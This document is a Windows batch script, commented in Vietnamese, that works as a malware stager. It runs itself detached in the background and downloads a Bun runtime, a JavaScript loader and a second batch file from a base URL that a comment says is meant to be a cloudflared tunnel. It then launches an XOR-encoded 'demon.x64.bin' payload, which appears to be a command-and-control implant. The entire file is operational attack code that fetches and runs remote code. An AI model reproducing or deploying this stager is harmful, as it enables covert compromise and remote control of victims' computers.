@echo off
setlocal
rem ============================================================
rem  URL TUNNEL STAGING — moi lan tao tunnel moi chi sua dong nay
rem  (cloudflared tunnel --url http://localhost:8080)
rem ============================================================
set "BASE=http://192.168.100.1:8080"

if /i "%~1"=="--bg" goto :run
if "%~1"=="" goto :detach_noarg
start "" cmd /c ""%~f0" --bg %~1"
exit /b 0
:detach_noarg
start "" cmd /c ""%~f0" --bg"
exit /b 0

:run
cd /d C:\Users\windows
if not "%~2"=="" set "BASE=%~2"

rem khong chay chong: bun.exe dang chay thi thoat
tasklist /fi "imagename eq bun.exe" 2>nul | find /i "bun.exe" >nul
if %errorlevel%==0 exit /b 0

rem lock chong 2 stage.bat chay cung luc; nếu lock quá 120s coi như stale
if not exist "C:\Users\windows\stage.lock" goto :havelock
powershell -NoProfile -Command "if (((Get-Date) - (Get-Item 'C:\Users\windows\stage.lock').LastWriteTime).TotalSeconds -gt 120) { Remove-Item 'C:\Users\windows\stage.lock' -Force }" >nul 2>&1
if exist "C:\Users\windows\stage.lock" exit /b 0
:havelock
> "C:\Users\windows\stage.lock" echo lock

if not exist "C:\Program Files\Bun\bun.exe" (
  if not exist "C:\Users\windows\bun.exe" curl.exe -s --retry 8 --retry-all-errors --retry-delay 3 --connect-timeout 15 --max-time 900 -o "C:\Users\windows\bun.exe" "%BASE%/bun.exe"
  if not exist "C:\Program Files\Bun" mkdir "C:\Program Files\Bun" >nul 2>&1
  if exist "C:\Users\windows\bun.exe" copy /y "C:\Users\windows\bun.exe" "C:\Program Files\Bun\bun.exe" >nul 2>&1
)
curl.exe -s --retry 8 --retry-all-errors --retry-delay 3 --max-time 60 -o "C:\Users\windows\bun_loader.js" "%BASE%/bun_loader.js"
curl.exe -s --retry 8 --retry-all-errors --retry-delay 3 --max-time 60 -o "C:\Users\windows\run_bun.bat" "%BASE%/run_bun.bat"
del "C:\Users\windows\stage.lock" >nul 2>&1
call "C:\Users\windows\run_bun.bat" "%BASE%/demon.x64.bin.xor"
